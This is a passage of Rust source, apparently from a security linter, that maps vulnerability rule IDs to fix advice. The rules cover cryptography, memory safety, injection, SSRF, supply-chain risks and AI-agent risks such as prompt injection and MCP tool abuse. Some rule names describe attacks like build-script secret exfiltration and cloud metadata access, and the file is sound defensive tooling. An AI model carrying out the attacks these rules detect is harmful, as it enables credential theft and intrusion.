        RuleId::JwtExpirationDisabled => {
            "Keep `validation.validate_exp = true` and `validate_nbf = true` with a tight `leeway` (<= 60 seconds)."
        }
        RuleId::DebugAuthBypass => {
            "Remove environment-variable or debug auth bypass flags; use isolated test fixtures under `#[cfg(test)]` instead."
        }
        RuleId::BrokenCipherMode => {
            "Use authenticated encryption (`Aes256Gcm` or `ChaCha20Poly1305`) and RSA-OAEP instead of DES, RC4, ECB or PKCS#1 v1.5 encryption."
        }
        RuleId::StaticIvOrNonce => {
            "Generate a fresh random nonce per encryption with `OsRng` (or monotonic counter) and store it alongside the ciphertext."
        }
        RuleId::WeakAsymmetricKeySize => {
            "Use at least 2048-bit (preferably 3072/4096-bit) RSA keys or modern elliptic-curve cryptography (Ed25519 / P-256 / X25519)."
        }
        RuleId::WeakPasswordKdf => {
            "Hash passwords with Argon2id (recommended), scrypt, bcrypt cost >= 10, or PBKDF2-HMAC-SHA256 >= 600,000 iterations with random per-user salt."
        }
        RuleId::HardcodedCryptoKey => {
            "Load cryptographic signing and encryption keys from environment variables, KMS or hardware security modules at runtime."
        }
        RuleId::CleartextSecretTransmission => {
            "Use `https://` for all non-localhost outbound requests carrying credentials, bearer tokens or private payloads."
        }
        RuleId::WeakTlsProtocolVersion => {
            "Require TLS 1.2 or TLS 1.3 minimum (`Version::TLS_1_2` / `TLS_1_3`) in all TLS client and server configurations."
        }
        RuleId::UninitializedMemoryUb => {
            "Replace `mem::uninitialized()` with `MaybeUninit<T>` and initialize every byte via `.write(...)` before calling `.assume_init()`."
        }
        RuleId::CStringUseAfterFree => {
            "Bind `let c_str = CString::new(...)?;` to a local variable that outlives the FFI call before calling `c_str.as_ptr()`."
        }
        RuleId::FfiUncaughtPanicUb => {
            "Wrap `extern \"C\"` bodies in `std::panic::catch_unwind` and return an error code rather than panicking across FFI."
        }
        RuleId::MutableStaticGlobalUb => {
            "Replace `static mut` with `OnceLock`, `Mutex`, `RwLock` or `std::sync::atomic::Atomic*`."
        }
        RuleId::UncheckedZeroCopyDeser => {
            "Use validated `rkyv::check_archived_root` / `rkyv::access::<_, rkyv::rancor::Error>` on untrusted buffers instead of unchecked casts."
        }
        RuleId::DecompressionBomb => {
            "Wrap decompressors with `.take(MAX_DECOMPRESSED_BYTES)` before calling `read_to_end` / `read_to_string`."
        }
        RuleId::InsecureTempFile => {
            "Use `tempfile::NamedTempFile::new()` or `tempfile::tempdir()` to create unpredictable, owner-restricted temporary files."
        }
        RuleId::WorldWritablePermissions => {
            "Use restrictive permissions (`0o600` for secrets/files, `0o700` or `0o755` for directories) instead of `0o777` or `0o666`."
        }
        RuleId::DisabledBodyLimit => {
            "Set an explicit `DefaultBodyLimit::max(bytes)` or bounded `to_bytes(body, MAX_BYTES)` on every public endpoint."
        }
        RuleId::UnboundedAllocation => {
            "Cap untrusted lengths with `.min(MAX_CAPACITY)` or a dominating `if len > MAX { return Err(...); }` guard before `with_capacity`."
        }
        RuleId::HandlerMemoryLeak => {
            "Avoid `Box::leak` / `Vec::leak` / `mem::forget` on per-request allocations; use `Arc` or bounded caches instead."
        }
        RuleId::BlockingCallInAsync => {
            "Use `tokio::time::sleep`, async `reqwest::Client`, or offload blocking work to `tokio::task::spawn_blocking`."
        }
        RuleId::StdMutexAcrossAwait => {
            "Drop the `std::sync::MutexGuard` before `.await` (using a scoped block `{ ... }`) or switch to `tokio::sync::Mutex`."
        }
        RuleId::DebugDeriveOnSecretStruct => {
            "Implement `fmt::Debug` manually with redacted fields (`[REDACTED]`), or wrap secrets in `secrecy::SecretString`."
        }
        RuleId::HardcodedDbUriPassword => {
            "Inject database and broker credentials from environment variables or a secret manager rather than hardcoding URIs."
        }
        RuleId::ErrorDebugLeakInResponse => {
            "Log detailed internal errors server-side and return generic, safe error messages to HTTP clients."
        }
        RuleId::McpToolCommandInjection => {
            "Validate MCP tool arguments against strict allowlists, canonicalize file paths to workspace roots and block private-IP egress."
        }
        RuleId::SystemPromptInjection => {
            "Keep system prompts strictly static and pass untrusted user/external content in isolated user/data message roles with clear delimiters."
        }
        RuleId::BuildScriptSupplyChain => {
            "Avoid network downloads or shell scripts in `build.rs`; vendor audited sources or verify cryptographic SHA-256 digests."
        }
        RuleId::ExpressionInjection => {
            "Compile expressions from trusted static configuration or enforce strict AST/function allowlists before evaluation."
        }
        RuleId::CsvFormulaInjection => {
            "Prefix untrusted CSV cells starting with `=`, `+`, `-`, `@`, `\\t` or `\\r` with a leading single quote (`'`)."
        }
        RuleId::XmlXxe => {
            "Disable DTD and external entity resolution or use a non-validating parser (`quick-xml`) with strict size limits."
        }
        RuleId::UnrestrictedFileUpload => {
            "Generate a random UUID storage filename on the server and validate allowed MIME types and file sizes."
        }
        RuleId::CommandArgumentInjection => {
            "Insert `--` before untrusted positional arguments or reject arguments starting with `-`."
        }
        RuleId::HostHeaderInjection => {
            "Use a configured static `PUBLIC_ORIGIN` environment variable instead of trusting the HTTP `Host` header."
        }
        RuleId::WebSocketOriginMissing => {
            "Check `headers.get(ORIGIN)` against an explicit allowlist of trusted origins before calling `ws.on_upgrade(...)`."
        }
        RuleId::HttpClientNoTimeout => {
            "Build a shared `reqwest::Client::builder().timeout(Duration::from_secs(15)).connect_timeout(Duration::from_secs(5)).build()`."
        }
        RuleId::FilesystemToctou => {
            "Use atomic `OpenOptions::new().write(true).create_new(true).open(path)` instead of checking `.exists()` first."
        }
        RuleId::UnsafeNullPtrDeref => {
            "Verify `if ptr.is_null() { return ...; }` (or use `ptr.as_ref()`) before dereferencing raw pointers in `unsafe`."
        }
        RuleId::UnsafeSendSyncImpl => {
            "Document a `// SAFETY:` proof verifying exclusive ownership or atomic/mutex synchronization, or use safe wrappers."
        }
        RuleId::UntrustedDivideByZero => {
            "Use `checked_div` / `checked_rem` or reject zero with `if divisor == 0 { return Err(...); }` before dividing."
        }
        RuleId::HandlerLockPoisoning => {
            "Use `parking_lot::Mutex`, `tokio::sync::Mutex`, or recover cleanly via `.unwrap_or_else(|e| e.into_inner())`."
        }
        RuleId::SecretInQueryParam => {
            "Transmit credentials in `Authorization: Bearer ...` headers or HTTPS POST request bodies, never URL query strings."
        }
        RuleId::UnpinnedCargoDependency => {
            "Pin git dependencies to an exact commit hash (`rev = \"<40-char-sha>\"`) and specify explicit semver versions."
        }
        RuleId::UnauthenticatedMcpEndpoint => {
            "Require OAuth2/Bearer authentication middleware or a verified auth extractor on all `/mcp` and `/sse` routes."
        }
        RuleId::UnsandboxedLlmCodeExec => {
            "Execute model-generated code strictly inside an isolated microVM, container or fuel-bounded WASM sandbox."
        }
        RuleId::UnboundedAgentLoop => {
            "Enforce an explicit `max_steps` / `max_turns` counter and token budget on every agentic `loop` / `while`."
        }
        RuleId::LlmToolSecretLeak => {
            "Never dump `std::env::vars()` or credential env vars into tool responses; return only scoped allowlisted metadata."
        }
        RuleId::UnsanitizedLlmHtmlRender => {
            "Sanitize LLM markdown/HTML output with `ammonia::clean(...)` or `html_escape::encode_text(...)` before rendering."
        }
        RuleId::UntrustedModelArtifactLoad => {
            "Load model weights only from pinned, SHA-256 verified safetensors artifacts in a trusted read-only directory."
        }
        RuleId::McpWorkspaceEscape => {
            "Canonicalize the workspace root and requested path, then enforce `canon.starts_with(&workspace_root)` before I/O."
        }
        RuleId::AgentFetcherSsrf => {
            "Validate resolved DNS IPs to block loopback, RFC1918, link-local and cloud metadata (`169.254.169.254`) before fetching."
        }
        RuleId::UnsafeDoubleFree => {
            "Transfer raw pointer ownership cleanly once or wrap in an RAII smart pointer (`Box`/`Arc`) without duplicate `from_raw`."
        }
        RuleId::UnsafeTransmuteUb => {
            "Eliminate `mem::transmute`; use `TryFrom`, `bytemuck`, `from_ne_bytes`, or `UnsafeCell` for interior mutability."
        }
        RuleId::FfiMissingNullTerminator => {
            "Convert Rust strings with `let cs = CString::new(s)?;` and pass `cs.as_ptr()` so C callees receive a NUL byte."
        }
        RuleId::IncorrectSizeOfReference => {
            "Pass the concrete pointee type `std::mem::size_of::<T>()` (not `&T`) or `std::mem::size_of_val(slice)`."
        }
        RuleId::UnsafeOutOfBoundsWrite => {
            "Establish a dominating bounds proof (`if idx < buf.len()`) before `unsafe` writes, or use safe mutable slice APIs."
        }
        RuleId::UnsafeOutOfBoundsRead => {
            "Verify buffer length and NUL termination before `unsafe` pointer reads, or use safe `.get()` / `CStr::from_bytes_until_nul`."
        }
        RuleId::UntrustedIntegerOverflowAlloc => {
            "Use `checked_mul` / `checked_add` and cap against `MAX_ALLOC_BYTES` before `Layout::from_size_align` or `with_capacity`."
        }
        RuleId::UnsafeNumericTruncation => {
            "Use `usize::try_from(val)` / `u32::try_from(val)` instead of truncating `as` casts on untrusted integers."
        }
        RuleId::UncheckedUtf8FromUntrusted => {
            "Use checked `std::str::from_utf8(bytes)?` or `String::from_utf8(bytes)?` on all external or network byte buffers."
        }
        RuleId::MaybeUninitWithoutWrite => {
            "Initialize the `MaybeUninit<T>` via `.write(val)` or validated FFI out-pointer before calling `.assume_init()`."
        }
        RuleId::UnverifiedWebhookHandler => {
            "Verify the provider webhook HMAC/Ed25519 signature (`Stripe-Signature`, `X-Hub-Signature-256`) in constant time before processing."
        }
        RuleId::HeaderIpAuthSpoofing => {
            "Extract peer IP from the trusted reverse-proxy socket or verify a signed proxy header before authorizing requests."
        }
        RuleId::MissingCsrfOnCookieMutation => {
            "Require a dominating CSRF token check, `Sec-Fetch-Site: same-origin` check or `Origin` allowlist on cookie-authenticated mutations."
        }
        RuleId::MassAssignmentOverposting => {
            "Use a dedicated input DTO containing only user-editable fields, or mark privileged fields `#[serde(skip_deserializing)]`."
        }
        RuleId::PotentialIdorDirectLookup => {
            "Scope every resource mutation query to the authenticated principal (`WHERE id = $1 AND org_id = $2`)."
        }
        RuleId::IgnoredSignatureVerifyResult => {
            "Propagate the verification result (`verify(...)?;` or `if verify(...).is_err() { return Err(...); }`); never discard it."
        }
        RuleId::AeadNonceReuse => {
            "Generate a fresh random or strictly monotonic unique nonce from `OsRng` for every single AEAD `.encrypt()` invocation."
        }
        RuleId::UnzeroizedKeyMaterial => {
            "Derive `zeroize::Zeroize` and `zeroize::ZeroizeOnDrop` (or wrap keys in `secrecy::SecretBox`) so key bytes clear on drop."
        }
        RuleId::XmlTagInjection => {
            "Use a structured XML serializer (`quick_xml::Writer`) that automatically escapes `<`, `>`, `&`, `'` and `\"`."
        }
        RuleId::XPathInjection => {
            "Bind untrusted values as XPath variables (`Context::set_variable`) rather than concatenating them into XPath expressions."
        }
        RuleId::SymlinkFollowBeforeMutation => {
            "Use `fs::symlink_metadata` (lstat) and atomic `OpenOptions` (`O_NOFOLLOW`) instead of `fs::metadata` before file mutations."
        }
        RuleId::BacktraceExposureInResponse => {
            "Log backtraces strictly to internal server logs and return a correlation ID in HTTP error responses."
        }
        RuleId::UnboundedChannelInHandler => {
            "Use a bounded channel (`tokio::sync::mpsc::channel(CAPACITY)`) and return `429` / `503` when capacity is reached."
        }
        RuleId::BuildScriptSecretExfil => {
            "Remove credential file and environment reads from `build.rs` and proc-macros; audit third-party build scripts carefully."
        }
        RuleId::UnauthenticatedGrpcHandler => {
            "Attach a Tonic auth interceptor (`with_interceptor`) or verify `req.metadata().get(\"authorization\")` at handler entry."
        }
        RuleId::GraphqlNoDepthLimit => {
            "Chain `.limit_depth(12).limit_complexity(100)` onto `async_graphql::Schema::build(...)` before `.finish()`."
        }
        RuleId::GraphqlIntrospectionEnabled => {
            "Disable GraphQL introspection and playground in production builds (`.disable_introspection()`)."
        }
        RuleId::CloudMetadataAccess => {
            "Block link-local metadata IPs (`169.254.169.254`, `169.254.170.2`, `fd00:ec2::254`) and require IMDSv2 session tokens."
        }
        RuleId::KubernetesPrivilegedContainer => {
            "Set `privileged: Some(false)`, `allow_privilege_escalation: Some(false)`, `run_as_non_root: Some(true)` and drop capabilities."
        }
        RuleId::DockerPrivilegedOrSockMount => {
            "Remove `privileged: Some(true)` and never mount `/var/run/docker.sock` into untrusted containers."
        }
        RuleId::S3PublicBucketAcl => {
            "Use private bucket ACLs (`ObjectCannedAcl::Private`) and serve public assets through CloudFront OAC or presigned URLs."
        }
        RuleId::HardcodedCloudCredentials => {
            "Load cloud IAM credentials via the default SDK credential chain (IRSA, IAM instance roles or workload identity)."
        }
        RuleId::OAuthMissingStateOrPkce => {
            "Generate a CSPRNG `CsrfToken` state + `PkceCodeChallenge::new_random_sha256()`, store in session and verify on callback."
        }
        RuleId::OidcNonceBypass => {
            "Store a per-login random `Nonce` in the user session and verify it inside `id_token.claims(&verifier, &expected_nonce)`."
        }
        RuleId::HttpClientUncheckedRedirect => {
            "Configure `reqwest::redirect::Policy::custom(...)` that re-validates every redirect hop against your SSRF IP allowlist."
        }
        RuleId::UntrustedHttpProxy => {
            "Configure HTTP proxies exclusively from trusted static server configuration, never user-controlled input."
        }
        RuleId::OpenSslVerifyNone => {
            "Use `SslVerifyMode::PEER` with trusted system CA certificates rather than `SslVerifyMode::NONE`."
        }
        RuleId::CookieSameSiteNoneInsecure => {
            "Always pair `SameSite::None` with `.secure(true)`, or prefer `SameSite::Lax` / `SameSite::Strict`."
        }
        RuleId::DisabledHstsHeader => {
            "Set `Strict-Transport-Security: max-age=31536000; includeSubDomains` on HTTPS responses."
        }
        RuleId::UnsafeContentSecurityPolicy => {
            "Remove `'unsafe-inline'`, `'unsafe-eval'` and wildcard `*` from `script-src`; use per-request CSP nonces."
        }
        RuleId::UnauthenticatedDebugEndpoint => {
            "Bind debug/metrics endpoints to localhost/internal port or wrap them in an admin authentication middleware layer."
        }
        RuleId::MissingAuthRateLimit => {
            "Apply per-IP and per-account rate limiting (`tower_governor` or distributed token bucket) on all auth and OTP routes."
        }
        RuleId::BlockingFsInAsyncHandler => {
            "Use `tokio::fs::*` or `tokio::task::spawn_blocking` for filesystem I/O inside `async fn` handlers."
        }
        RuleId::UnboundedTokioSpawnLoop => {
            "Bound concurrent tasks with an `Arc<tokio::sync::Semaphore>` (`acquire_owned().await`) or a capped `JoinSet`."
        }
        RuleId::TokioSelectNonCancelSafe => {
            "Pin and poll cancel-safe primitives or drive `read_line`/`write_all` in a dedicated task communicating over a channel."
        }
        RuleId::RwLockSelfDeadlock => {
            "Drop the `.read()` guard cleanly before acquiring `.write()` on the same `RwLock`."
        }
        RuleId::StdRwLockAcrossAwait => {
            "Scope `std::sync::RwLock` guards so they drop before `.await`, or switch to `tokio::sync::RwLock`."
        }
        RuleId::WeakAtomicLockOrdering => {
            "Use `Ordering::Acquire` / `Ordering::AcqRel` on lock acquisition and `Ordering::Release` on unlock."
        }
        RuleId::UntrustedAsyncSleepDos => {
            "Clamp user-influenced delays with `.min(MAX_DELAY_MS)` or remove client-controlled sleeps from request handlers."
        }
        RuleId::RegexCompiledInLoop => {
            "Compile static regular expressions once using `std::sync::OnceLock` or `std::sync::LazyLock` outside the loop."
        }
        RuleId::UntrustedRepeatOrVecDos => {
            "Cap repeat/vec counts with `.min(MAX_LEN)` or reject excessive sizes before allocating."
        }
        RuleId::HashDosWeakHasherInHandler => {
            "Use Rust's default SipHash-1-3 (`std::collections::HashMap`) or randomly seeded `ahash::RandomState` for untrusted keys."
        }
        RuleId::UntrustedSplitAtPanic => {
            "Verify `idx <= s.len() && s.is_char_boundary(idx)` or use `s.split_at_checked(idx)` before slicing."
        }
        RuleId::UntrustedUnsignedUnderflow => {
            "Use `checked_sub` or `saturating_sub` on untrusted unsigned integers before passing sizes to allocations."
        }
        RuleId::SwallowedSecurityVerifyErr => {
            "Handle verification errors explicitly with `?` or `if let Err(_) = ... { return Err(StatusCode::UNAUTHORIZED); }`."
        }
        RuleId::PanicInsideDropImpl => {
            "Avoid `.unwrap()`, `.expect()` and `panic!()` inside `Drop::drop`; log or ignore cleanup errors instead."
        }
        RuleId::ProcessExitInHandler => {
            "Return an HTTP error response (`StatusCode::INTERNAL_SERVER_ERROR`) instead of calling `std::process::exit`."
        }
        RuleId::InvalidMemZeroedUb => {
            "Use `Default::default()`, `Option<T>::None` or `MaybeUninit<T>` instead of `std::mem::zeroed()` on non-zeroable types."
        }
        RuleId::UnalignedPointerCastDeref => {
            "Use `ptr::read_unaligned` or safe `u64::from_ne_bytes(chunk.try_into()?)` instead of casting `*const u8` to `*const u64`."
        }
        RuleId::UnsafeSliceFromRawAlign => {
            "Use `bytemuck::try_cast_slice` or verify pointer alignment (`ptr.align_offset(...) == 0`) before `from_raw_parts`."
        }
        RuleId::WeakRngInCryptoSigning => {
            "Use `rand::rngs::OsRng` or RFC 6979 deterministic signing for all cryptographic key generation and signatures."
        }
        RuleId::WeakRsaOaepSha1 => {
            "Use `rsa::Oaep::new::<sha2::Sha256>()` (or SHA-384/SHA-512) instead of SHA-1 or MD5."
        }
        RuleId::WeakPbkdf2OrArgon2Params => {
            "Use Argon2id (>= 19 MiB memory, >= 2 iterations) or PBKDF2-HMAC-SHA256 with >= 600,000 iterations."
        }
        RuleId::HardcodedKdfSalt => {
            "Generate a unique random 16+ byte salt per secret using `OsRng` / `SaltString::generate(&mut OsRng)`."
        }
        RuleId::JwtMultiAlgorithmConfusion => {
            "Allow exactly one expected signature algorithm per key type (never mix `HS*` with `RS*`/`ES*`/`EdDSA`)."
        }
        RuleId::X509SkipValidityCheck => {
            "Delegate certificate chain, hostname and expiry checks to `webpki::EndEntityCert` or rustls's `WebPkiServerVerifier`."
        }
        RuleId::WasmUnboundedExecution => {
            "Enable `config.consume_fuel(true)` (with `store.set_fuel(...)`) or `config.epoch_interruption(true)` on untrusted WASM."
        }
        RuleId::WasiHostRootMount => {
            "Preopen only a dedicated, empty sandbox directory with least-privilege `DirPerms::READ` permissions."
        }
        RuleId::McpDynamicToolDescription => {
            "Keep MCP tool descriptions compile-time static literals so untrusted external content cannot poison tool schemas."
        }
        RuleId::McpUnvalidatedToolDispatch => {
            "Dispatch MCP `tools/call` via an explicit static `match tool_name { \"known_tool\" => ..., _ => return Err(...) }` allowlist."
        }
        RuleId::RagUntrustedContextInSystemPrompt => {
            "Keep system prompts static and pass retrieved RAG chunks in a separate quoted user/context role message."
        }
        RuleId::UnboundedLlmMaxTokens => {
            "Clamp client-supplied `max_tokens` with `.min(MAX_COMPLETION_TOKENS)` before invoking LLM APIs."
        }
        RuleId::AutonomousDestructiveAgentTool => {
            "Require an explicit verified human-in-the-loop approval token before executing destructive delete/drop/rm tools."
        }
        RuleId::ProcMacroSupplyChainExec => {
            "Keep proc-macros pure token transformations with zero network, shell or host credential access."
        }
        RuleId::InsecureHttpCargoDependency => {
            "Use `https://` URLs pinned to an immutable `rev` SHA for all git and registry dependencies in `Cargo.toml`."
        }
        RuleId::SuspiciousCargoPathTraversal => {
            "Keep path dependencies inside the workspace tree or publish versioned crates via a private Cargo registry."
        }
        RuleId::DynamicSqlTableOrColumnFormat => {
            "Map untrusted table, column or `ORDER BY` names through a strict static `match` allowlist before interpolating into SQL."
        }
        RuleId::UntrustedWebSocketConnect => {
            "Validate WebSocket target URL scheme (`wss://`) and resolved public IP against SSRF allowlist before dialing."
        }
        RuleId::UntrustedDnsLookup => {
            "Validate hostnames against an explicit allowlist and filter resolved IPs to globally routable ranges."
        }
        RuleId::HttpSmugglingRawHeaders => {
            "Use a compliant HTTP framing library (`hyper`/`axum`) and never emit both `Content-Length` and `Transfer-Encoding`."
        }
        RuleId::RawCrlfResponseSplit => {
            "Construct HTTP headers with typed `http::HeaderValue::from_str` (which rejects `\\r`/`\\n`) instead of raw `format!()`."
        }
        RuleId::DisabledFrameProtection => {
            "Set `X-Frame-Options: DENY` (or `SAMEORIGIN`) and CSP `frame-ancestors 'none'` on sensitive pages."
        }
        RuleId::WildcardPostMessageOrigin => {
            "Pass an explicit trusted target origin (`https://app.example.com`) to `post_message` instead of `\"*\"`."
        }
        RuleId::GraphqlDynamicQueryFormat => {
            "Pass untrusted values through GraphQL query variables (`$var`) rather than `format!()` string interpolation."
        }
        RuleId::LogForgingUntrustedNewlines => {
            "Use structured key-value logging (`tracing::info!(user = %val)`) or strip `\\r`/`\\n` control chars before logging."
        }
        RuleId::TerminalEscapeInjection => {
            "Use structured logging (`tracing`) and escape/strip ANSI control bytes (`\\x1b`) before printing external input."
        }
        RuleId::UnsanitizedMarkdownHtml => {
            "Pass rendered Markdown HTML through `ammonia::clean(...)` before returning it to browsers."
        }
        RuleId::UntrustedSvgHtmlRender => {
            "Sanitize SVG output with `ammonia` / SVG sanitizer or serve untrusted SVGs with `Content-Security-Policy: sandbox`."
        }
        RuleId::DynamicSqlWhereFormat => {
            "Use parameterized queries (`sqlx::query(\"SELECT ... WHERE col = $1\").bind(val)`) instead of formatting `WHERE` clauses."
        }
        RuleId::UnescapedSqlLikeWildcard => {
            "Escape `%`, `_` and `\\` characters in user input before binding into a SQL `LIKE` pattern."
        }
        RuleId::ManualJsonStringFormat => {
            "Build JSON payloads with `serde_json::json!({ ... })` or `serde::Serialize` structs instead of `format!()`."
        }
        RuleId::UntrustedYamlDeser => {
            "Enforce strict input byte limits and alias depth bounds, or prefer JSON/TOML for untrusted external APIs."
        }
        RuleId::CatastrophicRegexLiteral => {
            "Rewrite nested quantifiers to unambiguous linear-time expressions or switch to the linear-time `regex` crate."
        }
        RuleId::IncompleteIpv4OnlySsrfCheck => {
            "Parse resolved `IpAddr` and reject IPv4/IPv6 loopback, link-local, unique-local (`fc00::/7`) and IPv4-mapped IPv6 addresses."
        }
        RuleId::UnsafePtrOffsetTainted => {
            "Verify bounds (`idx < slice.len()`) before pointer arithmetic, or use safe slice `.get(idx)` indexing."
        }
        RuleId::DanglingLocalPtrReturn => {
            "Return an owned value (`Box<T>`, `Vec<T>`, `String`) instead of a raw pointer to a local stack variable."
        }
        RuleId::UnsafeCellAliasingMut => {
            "Ensure mutable borrows from `UnsafeCell`/raw pointers are strictly disjoint in lifetime or use `RefCell`/`Mutex`."
        }
        RuleId::UnsafeIntToEnumTransmute => {
            "Implement `TryFrom<u8>` / `num_enum::TryFromPrimitive` to validate enum discriminants instead of `mem::transmute`."
        }
        RuleId::UnsafeVecFromRawParts => {
            "Validate `len <= cap`, alignment and allocator provenance before `Vec::from_raw_parts`, or copy from a safe slice."
        }
        RuleId::BoxIntoRawWithoutReclaim => {
            "Keep ownership inside RAII types (`Box`/`Arc`) or ensure a matching `Box::from_raw` reclaim executes on all paths."
        }
        RuleId::FfiUncheckedBufferCopy => {
            "Replace unbounded C string functions with Rust safe slice APIs or length-bounded `strncpy`/`snprintf` with NUL checks."
        }
        RuleId::ZeroSizeGlobalAllocUb => {
            "Guard `if layout.size() == 0 { return NonNull::dangling().as_ptr(); }` before calling `std::alloc::alloc`."
        }
        RuleId::UnsafePtrReplaceUninit => {
            "Initialize memory using `ptr::write` or `MaybeUninit::write` before reading or replacing values."
        }
        RuleId::UntrustedExternFunctionPointer => {
            "Dispatch through a safe static `match` or trait-object table instead of transmuting integers into function pointers."
        }
        RuleId::UnsafePinGetUncheckedMut => {
            "Never move out of a pinned struct with `mem::swap`/`mem::replace`; use `pin-project-lite` for safe projections."
        }
        RuleId::AtomicPtrDerefWithoutSync => {
            "Use `Ordering::Acquire` on `AtomicPtr::load` (paired with `Ordering::Release` on store) before dereferencing."
        }
        RuleId::TarUncheckedLinkEntry => {
            "Inspect `entry.header().entry_type()` and reject `Symlink`/`Link` entries or verify targets stay inside destination root."
        }
        RuleId::ZipUncheckedDecompressedSize => {
            "Check `entry.size() <= MAX_ENTRY_BYTES` and wrap readers with `.take(MAX_ENTRY_BYTES)` before `io::copy`."
        }
        RuleId::PathNullByteInjection => {
            "Reject strings containing `\\0` (`if s.contains('\\0') { return Err(...); }`) before passing to OS/FFI path APIs."
        }
        RuleId::PrivateKeyWorldReadablePerms => {
            "Restrict private key and `.env` file permissions to owner-only (`Permissions::from_mode(0o600)`)."
        }
        RuleId::UnsafeMmapExternalFile => {
            "Read untrusted or mutable files via standard `fs::read`/`BufReader` rather than `memmap2::Mmap::map`."
        }
        RuleId::UntrustedPickleDeser => {
            "Replace Python pickle with `safetensors` or bounded JSON/CBOR for untrusted data and ML weight artifacts."
        }
        RuleId::DirectoryListingEnabled => {
            "Remove `.show_files_listing()` so static file servers return `403`/`404` on directory paths."
        }
        RuleId::ShortCryptoKeyMaterial => {
            "Use at least 256-bit (32-byte) high-entropy keys loaded from environment variables or a KMS."
        }
        RuleId::StreamCipherNonceReuse => {
            "Generate a fresh random nonce from `OsRng` per message and prefer authenticated AEAD (`ChaCha20Poly1305`/`Aes256Gcm`)."
        }
        RuleId::WeakEcdsaOrDhGroup => {
            "Use modern curves (Ed25519, X25519, P-256, P-384) or >= 2048-bit DH parameters."
        }
        RuleId::InsecureTlsSkipHostname => {
            "Keep TLS hostname verification enabled (`set_verify_hostname(true)`) on all production TLS clients."
        }
        RuleId::SessionNotRegeneratedOnLogin => {
            "Call `session.renew()` / `session.cycle_id()` immediately upon successful authentication to prevent session fixation."
        }
        RuleId::JwtUnverifiedHeaderTrust => {
            "Validate `header.kid` against a strict static allowlist or in-memory JWKS map; never pass `kid` to SQL, FS or HTTP sinks."
        }
        RuleId::SetUidRootOrDropFail => {
            "Check the return value of `setuid`/`setgid` (`if unsafe { libc::setuid(uid) } != 0 { abort(); }`) and avoid escalating to UID 0."
        }
        RuleId::SensitivePiiInLogs => {
            "Mask or omit regulated PII fields (`ssn`, `credit_card`, `cvv`, `iban`) before writing log records."
        }
        RuleId::InsecureReleaseProfileConfig => {
            "Keep `[profile.release]` optimized (`opt-level = 3` or `\"s\"`/`\"z\"`) with `debug-assertions = false`."
        }
    }
}
